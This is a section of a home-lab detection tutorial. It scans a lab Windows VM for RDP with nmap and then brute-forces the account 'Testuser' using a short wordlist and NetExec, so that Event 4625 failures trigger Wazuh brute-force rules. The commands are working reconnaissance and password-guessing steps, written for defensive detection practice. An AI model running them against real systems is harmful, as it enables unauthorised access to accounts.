# Step 4 – Simulate the attack: reconnaissance and RDP brute-force

The attack is run from the **Kali** host against `WIN10-LAB` (`192.168.92.139`). It has two phases an
attacker would really follow: find the exposed service, then try to guess a password for it.

## 4.1 Reconnaissance – confirm the service is exposed

Before attacking, scan the target to confirm RDP is listening:

```bash
nmap -p 3389 192.168.92.139
```

```
Nmap scan report for 192.168.92.139
Host is up (0.00097s latency).

PORT     STATE SERVICE
3389/tcp open  ms-wbt-server
MAC Address: 00:0C:29:E9:0F:82 (VMware)
```

`3389/tcp open ms-wbt-server` confirms RDP is reachable, so it is a valid target. (The `VMware` MAC
vendor just confirms the target is the lab VM.)

| MITRE ATT&CK | [T1046 – Network Service Discovery](https://attack.mitre.org/techniques/T1046/) |
|---|---|

## 4.2 The brute-force

A small wordlist that ends with the real password, so the run produces a burst of failures (and,
optionally, one success):

```bash
cat > /tmp/pw.txt <<'EOF'
123456
password
admin
letmein
qwerty
Welcome1
P@ssw0rd
root
toor
changeme
Password1
abc123
iloveyou
Password123
EOF
```

Run the password-guessing attack against the account `Testuser`:

```bash
# NetExec RDP module (performs NLA auth, so each failure is logged as 4625 on Windows)
nxc rdp 192.168.92.139 -u Testuser -P /tmp/pw.txt
```

| MITRE ATT&CK | [T1110 – Brute Force](https://attack.mitre.org/techniques/T1110/) |
|---|---|

> **Note on the tool:** `nxc` (NetExec, formerly CrackMapExec) tests credentials over a chosen protocol
> (`rdp`, `smb`, `winrm`, …). The RDP module authenticates through NLA, which makes Windows record each
> failed attempt as **Event ID 4625** — the signal the detection depends on. (A plain Hydra RDP run did
> not always produce clean 4625 events in this lab, which is why NetExec/SMB was used to verify the
> pipeline.)

## 4.3 What the attack produces

| On the target | What appears |
|---|---|
| Windows Security log | One **4625** (failed logon) per wrong password, `Account Name: Testuser`, `Logon Type: 3`, source = the Kali host |
| (if the real password is tried) | One **4624** (successful logon) |

These events are forwarded by the agent and correlated by Wazuh in **Step 5** — a single failure is a
low-severity `60122`, while the burst from this attack raises the brute-force rule `60204`.
